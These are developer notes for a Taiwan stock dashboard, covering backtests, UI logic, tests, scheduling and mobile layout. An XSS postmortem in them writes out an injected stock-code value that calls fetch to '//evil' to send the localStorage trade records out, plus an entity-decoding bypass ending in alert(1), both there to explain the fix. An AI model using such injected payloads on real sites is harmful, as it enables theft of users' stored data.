| 溫度 | 佔比 | 20日勝率 | 60日平均 | 60日勝率 | 120日勝率 |
|------|------|---------|---------|---------|----------|
| 大牛 | 44.1% | 66.5% | **+8.07%** | **74.8%** | **83.1%** |
| 小牛 | 18.0% | 66.0% | +5.64% | 64.6% | 70.4% |
| 橫盤 | 15.8% | 66.9% | +4.52% | 65.9% | 71.3% |
| 小熊 | 9.3% | 54.5% | +1.57% | 58.0% | 70.7% |
| 大熊 | 12.8% | 47.6% | +2.74% | 55.1% | 65.3% |
| 不看溫度 | 100% | 62.9% | +5.76% | 67.4% | 75.3% |

實際可用的結論是**避開小熊／大熊**，不是「等大牛才進場」——前三檔（大牛／小牛／橫盤）
20 日勝率都在 66–67%，彼此在雜訊範圍內。

⚠️ 逐年檢查「大牛 vs 空頭」只有 2/4 年成立（2022 ✓、2023 ✗、2024 ✗、2025 ✓），
而且這 5 年台股整體是多頭（大牛佔 44% 的日子）。樣本偏斜，不要當成穩定規律。

注意這與**個股**的結論不同：先前測個股補漲訊號時，橫盤（+2.9%）反而優於大牛（+2.4%）。
買大盤吃的是趨勢，買落後個股吃的是輪動，兩者本來就不同方向。

`market_levels()` 可被匯入，回傳 `{日期: 溫度}`，供其他回測依當天市場狀態分組
（`backtest_belowlow.py` 已接上）。溫度隨時可從 `twii_history` 回推，不需要當初記錄。

---

## 機會懶人包（cheat-grid）

放在加權指數走勢與題材回顧之間，三種「為什麼現在可以買」的理由並列：

| 卡片 | 條件 | 資料來源 |
|------|------|---------|
| ① 專家評估基本面 | 現價 < 全體分析師最低目標 | `analyst_targets[code].low` |
| ② 相信護國神山 | 台積電跌破 5／10／20 日線（✓＝已跌破） | `histories["2330"].closes` |
| ③ 相信整體族群 | 題材補漲落後龍頭 8–12 個百分點 | `opportunities[].gap` |

**刻意不取交集。** 三者背後的假設互相獨立、甚至互相打架——專家目標價是跟著股價
事後調整的，題材補漲挑的卻是還沒漲的，兩者交集常常是空的。而且回測兩次證明
在這個儀表板上「交集＝更強」是錯的（突破均線＋題材補漲 勝率 52.1%，
低於單獨任一項的 54.9%）。並列讓使用者自己選要相信哪一套，而不是硬湊綜合分數。

⚠️ 「有分析師覆蓋」的檔數要用 `Object.values(analystTargets).filter(a => a.mean).length`——
`analyst_targets` 裡含無人追蹤的空殼（`covered: false`），直接數 keys 會多算 16 檔。

---

## 週報（generate_report.py）

每週五由 `update-data.yml` 產生 `weekly_report.html`。

⚠️ **它讀 `data.json` 的 `histories`，而那份已被 `compact_histories()` 壓縮過**——
每檔的 `labels` 被抽成共用的 `history_dates`，個股裡只留索引 `l`。
`calc_tw()` 原本直接讀 `h["labels"]`，壓縮後永遠是空的 → YTD 全部算不出來 →
週報的台股「今年以來」榜單整區空白（美股讀 `us_data.json`，沒被壓縮所以正常）。
現在會 fallback 到 `history_dates[l]`，並把 labels 尾端對齊 closes 長度。

**配色是台股慣例：漲＝紅（`--up:#F05656`）、跌＝綠（`--dn:#2EC96E`）。**
原本沿用美股配色（漲綠跌紅），跟儀表板其他頁面剛好相反。
警示框 `.alert` 用固定紅色而不是 `var(--dn)`——它是「壞消息」語意，
不該跟著漲跌色一起翻轉。

---

## 大盤日評上色（_colorSummary）

正數紅、負數綠（台股慣例），**數字前面的主體一起上色**——
一眼掃過去看的是「哪個題材強」，不是「+2.0 這個數字」。

涵蓋五種樣式，用單一個 master regex 一次掃完：

| 樣式 | 例 |
|------|-----|
| 個股 `名稱(代號) ±x%` | 華新科(2492) +6.7% |
| 題材 `名稱（±x%）` | 被動元件（+2.0%） |
| 括號點數 `（±N）` | （-692） |
| 單獨百分比 | -1.53% |
| 買超／賣超 N 億 | 原文沒有正負號，靠語意判斷 |

⚠️ **不能用多輪 replace**——第二輪會再匹配到第一輪插進去的 HTML，變成巢狀 span。

⚠️ 題材那條的名稱如果直接貪婪匹配，會把前面的連接詞一起吃掉
（「題材面以被動元件」整串變色）。所以用 `_themeNames()`（STOCKS 的 theme
＋ THEME_DESCS ＋ THEME_PARENT 的鍵與值）取最長的後綴切出真正的題材名，
取不到才退回原字串。

---

## 其他工具

**xbar 選單列 plugin**：`~/Documents/Claude/Projects/股票投資/taiwan-stocks.15m.py`
- 讀取本機 `data.json`
- 顯示大盤、三大法人、個股漲跌、機會點
- 安裝：複製到 `~/Library/Application Support/xbar/plugins/` 並 `chmod +x`

## 待辦：交易紀錄接上桌面小工具（2026-08-23）

`trades.html` 的交易紀錄目前只存在瀏覽器 localStorage（`stock_trades_v1`），
沒有落地檔案，本機 repo 讀不到，所以「Claude 專案總覽」桌面小工具目前只做
GitHub Actions 四支 workflow 的健康度檢查（見 `update_stock_health.sh`，
放在 Übersicht widget 資料夾裡，不在這個 repo 內），沒有接交易紀錄。

之後想做的：改成手動匯出備份（trades.html 既有的「匯出備份」按鈕）存到固定
路徑，小工具讀那個匯出檔案，顯示未平倉部位/最近操作。屆時再回來接。

---

## 監控名單只有 64 檔 — 別直接遍歷 `analyst_targets`

`stocks.js` 是唯一來源，`index.html` 的 `STOCKS` 與 `health_check.html` 的
`WATCH_STOCKS` 都是 64 檔，這部分本來就一致。**問題出在「列出個股」的區塊
不是從 STOCKS 走，而是從 `analyst_targets` 的鍵走**——那份有 **79 個鍵**：

| 多出來的 17 個 | 來自 |
|---------------|------|
| 2880 2884 2886 2887 | `tw_fetch_extra`（金融股，一併抓取但刻意不列入清單）|
| 3026 3090 6173 | `theme_groups` 專用，只給機會點偵測用 |
| 0050 0056 00662 00713 00757 00878 00891 00919 00929 00940 | ETF |

結果：法人目標價卡片牆是 **63 張**（不是 62），懶人包①的「共 N 檔有分析師
覆蓋」算成 **63**（正確是 58——62 檔裡有 4 檔沒有分析師覆蓋），
health_check 的掃描表卻是 62 → 兩頁對不起來。

修法是加一道共用關卡（`index.html`，緊接在 `STOCKS` 定義之後）：

```js
const WATCH_CODES = new Set(STOCKS.map(s => s.code));
const watchedTargets = () =>
  Object.entries(analystTargets).filter(([code]) => WATCH_CODES.has(code));
```

四處改用它：`renderCheatSheet()` 的 belowLow、同函式的覆蓋檔數、
`computeOppSets()` 的 B 集合、`renderAnalystTargets()` 的 `allCodes`。

⚠️ `renderAnalystTargets()` 的**手動記錄（`manualTargets`）不過濾**——
那是你自己敲進去的，在不在清單裡都該顯示。

⚠️ **ETF 加減碼區（`etfflow-grid`）刻意不過濾。** 它顯示的是「ETF 今天買賣了
什麼」，本來就會出現清單外的個股（1216 統一、2347 聯強…），過濾掉反而是錯的。

> 教訓：「清單統一」不等於「來源統一」。來源早就統一了，漏的是**消費端**——
> 任何 `Object.keys(analystTargets)` / `Object.entries(analystTargets)` 都要先問
> 「這個區塊是在列監控名單，還是在列別的東西」。


---

## 純函式測試（test_pure.py）

```bash
python3 test_pure.py     # 失敗會列出項目並 exit 1
```

`update-data.yml` 在**抓取之前**跑它。順序是刻意的：這些函式壞掉時不會拋例外，
只會安靜地把錯的數字寫進 `data.json`，所以要在寫檔之前擋，而不是事後看報表覺得怪。

範圍刻意很窄——只測「同輸入必得同輸出」的純函式，而且優先測**真的出過事**的：

| 測的東西 | 曾經的事故 |
|---------|-----------|
| `roc_to_ad_date()` | 認不得 `20260731`，把 07/31 的法人資料標成 08/03 |
| `merge_eps_history()` | Yahoo 視窗滑動，直接覆蓋讓早期 EPS 一去不回 |
| `split_heavy_payloads()` | 讀錯來源會把 5000 筆融資歷史砍成 30 筆 |
| `weekdays_between()` | 用「幾天」而非「幾個平日」，週末必誤報 |
| `stocks.json` 完整性 | 清單手改，錯字沒有任何機制會擋 |

不 mock HTTP、不測抓取——那些本來就會因為外部網站改版而壞，維護成本高於價值。
不依賴 pytest，Actions runner 不用多裝套件。

寫完有做突變測試確認它抓得到迴歸（拿掉西元 8 碼那條 → 測試確實失敗）。

---

## 漲跌不只用顏色（.sig）

紅漲綠跌原本是**唯一**的語意載體，紅綠色盲約佔男性 8%，分不出來等於整頁漲跌資訊全失。

```css
.up.sig::before{content:"▲"} .dn.sig::before{content:"▼"}
```

`.sig` 標的是「**帶正負號的變動量**」，不是「所有紅綠字」——
`fmtPrice()` 的股價與漲跌幅是兩個 span 都套 `.up`，全加會變成「▲2415.0 ▲+0.6%」。
index / us / health_check 三頁同步。

⚠️ `_colorSummary()` 的**買超／賣超那條刻意不加**：那兩個字本身就帶方向，
顏色不是唯一載體，加了變成「▲買超 366 億」反而怪。

> 順帶查證：`✓`／`✕`／`👍` 那些原本就是真的字元不是純色塊，那半邊的疑慮不成立。

---

## 已從版控移除的東西

- `__pycache__/*.pyc` — 六個 .pyc 曾被 commit，每次本機執行都製造假變更、還會參與
  merge 衝突。`.gitignore` 已加，但**還要跑一次 `git rm -r --cached __pycache__`** 才真的移出。

---

## 已移除：Podcast 精華頁（2026/09）

使用者反映根本沒在看，整條 pipeline 一起拿掉：

| 刪掉的東西 | 說明 |
|-----------|------|
| `podcast.html` | 頁面本身 |
| `fetch_podcast_summary.py`、`podcast_sources.json`、`podcast_summary.json` | 抓取腳本與資料 |
| `.github/workflows/update-podcast.yml` | 唯一跑在**自架 Mac runner** 的排程（07:30 TWN） |
| 七個頁面 ＋ `generate_report.py` 裡的導覽連結 | 共 9 行 |
| `check_freshness.py` 的 `podcast_summary.json` 檢查項 | 剩台股／美股兩項 |

**連帶影響**：現在沒有任何 workflow 需要自架 runner 了。
那台 Mac 不必再為了排程保持醒著，`sudo pmset repeat wake` 可以取消
（`sudo pmset repeat cancel`），`~/actions-runner` 的 launchd service 也可以停掉。
Whisper / Ollama 那些本機依賴同樣不再需要。

---

## XSS：使用者輸入絕對不要進 inline handler（2026/09 修）

實際存在過、已驗證可觸發的漏洞。修法與教訓都記在這裡，別再寫回去。

### 當時的問題

`trades.html` 把股票代號塞進 inline 事件處理器：

```js
onclick="toggleCode('${uid}')"      // uid = 代號 + ':held'
```

代號是使用者自己打的，也可能來自**匯入的備份檔**。代號裡放一個單引號就跳得出字串：

```
代號 = 2330');fetch('//evil',{method:'POST',body:localStorage.stock_trades_v1});//
```

那段程式跑在本站 origin 上，讀得到 localStorage 裡全部的交易紀錄並送出去。
攻擊路徑很現實：**傳一個備份檔給你匯入**。

### 為什麼「跳脫」不夠

inline handler 的屬性值會**先被 HTML 解碼、再當 JS 解析**。
所以把 `'` 換成 `&#39;` 完全沒用，瀏覽器會解回 `'`：

```html
<button onclick="f('a&#39;);alert(1);//')">   <!-- 解碼後 → f('a');alert(1);//') -->
```

這條實測驗證過。**只有 HTML 跳脫擋不住 inline handler。**

### 現在的做法（三層）

1. **不要 inline handler**。持股區改成 `data-act` / `data-uid` ＋ `document` 上的事件委派。
   屬性值只是資料，永遠不會被當程式碼，整類問題消失，不用每個插值點都記得跳脫。
   - ⚠️ 原本用來擋冒泡的 `onclick="event.stopPropagation()"` 必須一起改成 `data-act="noop"`，
     否則它會在事件傳到委派之前就攔掉，備註按鈕會失效（踩過）。
2. **`esc()` 要跳脫引號**（`"` 與 `'`），不是只有 `< > &`。
3. **代號走白名單** `cleanCode()`：只留 `[A-Za-z0-9.-]`。
   匯入時連同 `id` / `qty` / `price` / `side` / `market` 一起正規化，髒資料從源頭就進不來。

`index.html` 的手動券商目標價（`manual_broker_targets`）有同一類問題：
欄位直接進 `innerHTML`、代號進 `onclick="toggleStockDetail('${code}')"`。
已加 `escHtml()` 與 `cleanCode()`，且 `loadManualTargets()` 會把**既有的舊資料**也清一次。

### 檢查清單（之後改這些頁面時）

- [ ] 有沒有把非 `data.json` 來源的值放進 `onclick=` / `onchange=`？→ 改 data-* ＋ 委派
- [ ] 進 `innerHTML` 的使用者輸入有沒有過 `esc()` / `escHtml()`？
- [ ] 新的匯入／貼上入口有沒有做欄位正規化？

---

## 給排程讀的 `daily_summary.json`（2026/09 新增）

### 問題

每天有個 Cowork 雲端排程要讀這個儀表板寫分析報告，做法是用無頭瀏覽器抓
`https://stock-pi-rose.vercel.app`。從 2026/09 中旬起一直失敗：

| 方式 | 失敗原因 |
|------|---------|
| Playwright 無頭瀏覽器 | 雲端出口代理擋掉該網域 → `ERR_TUNNEL_CONNECTION_FAILED` |
| WebFetch | 網域存取要人工核准，無人值守排程沒人能按 → `PROVENANCE_REQUIRED` 逾時 |

紀錄上 9/14、9/15、9/16、9/21、9/23 都失敗，是持續性問題。

### 解法：不要抓網頁，直接讀 JSON

排程要的是數字，不是畫面。`build_daily_summary.js` 在 Actions 裡把網頁上
「要靠前端 JS 算」的東西全部先算好，寫進 `daily_summary.json`，排程直接讀：

```
https://raw.githubusercontent.com/abcdefgpeter123-ctrl/stock/main/daily_summary.json
```

`raw.githubusercontent.com` 是 GitHub 本身，雲端環境本來就要能連（不然 git
都不能用），完全繞過 Vercel 與瀏覽器。檔案約 70 KB。

### 裡面有什麼

`tw` / `us` 兩塊。`tw` 底下：

| 欄位 | 內容 |
|------|------|
| `market_status` | 牛熊分數、等級、8 項指標逐項成立與否 |
| `cheat_sheet` | 機會懶人包三格：跌破分析師最低目標／台積電均線／題材補漲 8–12pt |
| `opportunity_venn` | 機會點交集：`only_target_upside` / `only_theme_lag` / `both` |
| `analyst_targets` | 法人目標價，含 `upside_pct`、`below_low` |
| `stocks` | 逐檔的 MA5/20/60、站上與否、外資投信自營買賣超、外資持股比 |
| `market_summary` | 當日大盤日評原文 |

`cheat_sheet` / `venn` 這些原本只存在於瀏覽器 JS 裡，排程抓不到，
現在在來源就算好了。

### ⚠️ 改動時的注意事項

* **牛熊燈號直接載入 `market_status.js`**，不是另外用 Python 重寫一份。
  這是刻意的——那份邏輯已經被三個頁面共用，再多一份 Python 實作就會走鐘
  （這個專案被「同一份邏輯兩份實作」咬過：監控清單漏廣達）。
  所以這支是 **Node**，不是 Python。
* 懶人包與交集圖的**門檻**（分析師最低價、8–12pt、中位數優先）在前端與這裡
  各寫一次。兩邊都只是「篩選」，真正的計算都在 `data.json` 裡，所以不會算出
  不同數字；但**改門檻時兩邊都要改**。
* 兩支 workflow 都會重建（台股 18:30、美股 07:00），排程不論早晚讀到的都是最新的。
  美股那支跑的時候 `data.json` 還是前一晚的，`tw.prices_date` 會顯示實際日期。
* 讀不到來源檔時只印警告、**exit 0**，不讓摘要拖垮整個抓取流程。
  資料過期本來就由 `watchdog.yml` 從 `data.json` / `us_data.json` 把關。

### 驗證方式

改完後比對網頁與 JSON 應完全一致（2026/09/23 實測全中）：

```bash
node build_daily_summary.js
# 再開 index.html，主控台跑 computeOppSets() / marketStatusEval 對照
```

---

## 牛熊指標「AI 族群」→「AI 供應鏈」（2026/10）

`grp_20ma` 原本只用 AI伺服器ODM＋兼營廠 8 檔，改成 16 個題材約 45 檔
（晶圓代工、IC設計、封測、伺服器、散熱、電源、機構件、載板、光通訊、網通、
記憶體、被動元件、設備、矽晶圓、化合物半導體）。權重不變（1 分）。

4.5 年回測（2022/01–2026/05，看加權指數 20 日後報酬，成立 vs 不成立的差）：

| 版本 | 差距 | 每年翻轉 |
|---|---|---|
| 伺服器 8 檔平均（舊） | **−0.21pt** | 31.3 次（最吵） |
| AI 供應鏈 45 檔平均（新） | +1.02pt | **21.6 次**（最穩） |
| AI 供應鏈過半站上 20MA | +0.67pt | 29.2 次 |
| 全清單過半站上 20MA | +0.06pt | 29.7 次 |
| （參考）加權站上 20MA | +0.30pt | 25.2 次 |

⚠️ 全部候選（含加權站上 20MA）逐年檢查都只有 1/5 年成立——趨勢指標在這段
多頭樣本裡都沒有穩定的預測力。換掉的理由是**舊版範圍太窄、雜訊最大**，
不是新版能預測。

**題材清單只在 `market_status.js` 的 `MARKETS.TW.groupThemes` 一處**，
首頁、每日健檢、`build_daily_summary.js` 都從那裡取（原本在 5 個地方各寫一份）。
改了 `market_status.js` 記得把三頁的 `?v=` 一起往上加，否則舊快取會讀不到新欄位而報錯。

新指標（外資買賣超、融資增減）目前歷史只有約 60 天，**還不能回測**，先不加。

---

## 個股報價：交易所優先（2026/10）

`all_prices = {**yf_prices, **otc, **twse}`——**TWSE MI_INDEX／TPEX 優先，Yahoo 只當備援**。
之前是 Yahoo 優先，Yahoo 日 K 晚一天時「昨收」會取成前天，16 個交易日有 7 天整片漲跌幅算錯。

切換時踩到的第二個坑：MI_INDEX 的「漲跌(+/-)」是 HTML（`<p style= color:green>-</p>`），
舊程式只比對 `-`，**所有下跌都被算成上漲**。這個 bug 一直被 Yahoo 優先蓋住沒人發現。
兩者都有回歸測試（`test_prev_close_before`、`test_parse_twse_rwd_direction`）。

交叉檢查（進 `data.warnings`，頁面頂端提示）：
* 交易所 vs Yahoo：價差 >0.5% 或漲跌幅差 >0.3pt
* 漲跌幅 vs 歷史最後兩根 >0.5pt（交易所失效時唯一的防線）
* 交易所涵蓋 <80% 監控股
* **清單名稱 vs 交易所名稱完全沒有共同字** → 代號可能打錯（error）

最後一條是因為「亞光」在 stocks.json 一直寫成 **3484（那是崧騰）**，正確是 **3019**，
從清單建立以來顯示的都是別家公司。監控股的顯示名稱一律用清單上的，
交易所的簡稱（「國巨*」「世界」）不會蓋過去。

---

## 手機版：`mobile.css`（2026/10）

所有頁面共用，只在 `max-width:640px` 生效，電腦版不受影響（已驗證）。
375px 實測修改前 → 後：

| 項目 | 前 | 後 |
|---|---|---|
| 頂部導覽 | 文字被壓成直排 | 一排、可左右滑 |
| 首頁個股表格寬 | 1,016px | 607px（名稱固定左側） |
| 首頁總長 | 32,159px | 約 19,300px |
| 法人目標價區塊 | 約 14,000px | 約 2,200px（先顯示 8 張） |
| 首頁 <28px 的點擊目標 | 154 | 11 |

要點：
* 表格被撐寬的元兇是**題材分段標題列**（td[colspan] 的長說明不換行），不是欄位數。
* 手機藏「代號」「題材」兩欄（表格已依題材分段、代號點開看得到）；**「法人5日」不能藏**——
  個股詳情面板裡沒有法人買賣超，藏了手機上就看不到。
* 首頁的快速跳轉列與目標價收合寫在 index.html（`buildMobileJump()`、`showAllTargets`），
  跳轉列用小標題文字找區塊，改區塊順序不用同步改。
* 新頁面記得 `<link rel="stylesheet" href="mobile.css?v=1">`；改 mobile.css 要加版本號。


---

## 排程延遲：GitHub cron 不可靠（2026/12）

儀表板停在 11/30。GitHub 的排程是盡力而為，整點／半點是全球尖峰：
台股 18:30 的排程在 11/26–11/30 延遲 9–13 小時，12/01 那次超過 15 小時都沒跑。

對策（都在 `update-data.yml` 與 `fetch_data_full.py`）：

| 對策 | 為什麼 |
|---|---|
| 避開 :00/:30，改 18:17 | 降低撞上尖峰的機率 |
| 加 20:47、23:23 兩個備援 | 一次被跳過還有下一次 |
| `latest_session_date()`：資料已是最近交易日就略過 | 備援時段不會重複抓 |
| `in_tw_trading_hours()`：08:30–14:30 不抓 | 延遲到隔天盤中時，盤中價會被當成收盤寫進去 |
| 交易所日期比對改用 Yahoo 回報的交易日 | 原本用主機的 UTC 日期，延遲到台灣 08:00 後 UTC 已是隔天，交易所資料被整批丟掉 |
| `concurrency` 排隊 | 被延遲的多個排程擠在一起跑時，同時 push 會衝突 |

要在盤中強制跑（測試用）：環境變數 `FORCE_RUN=1`。
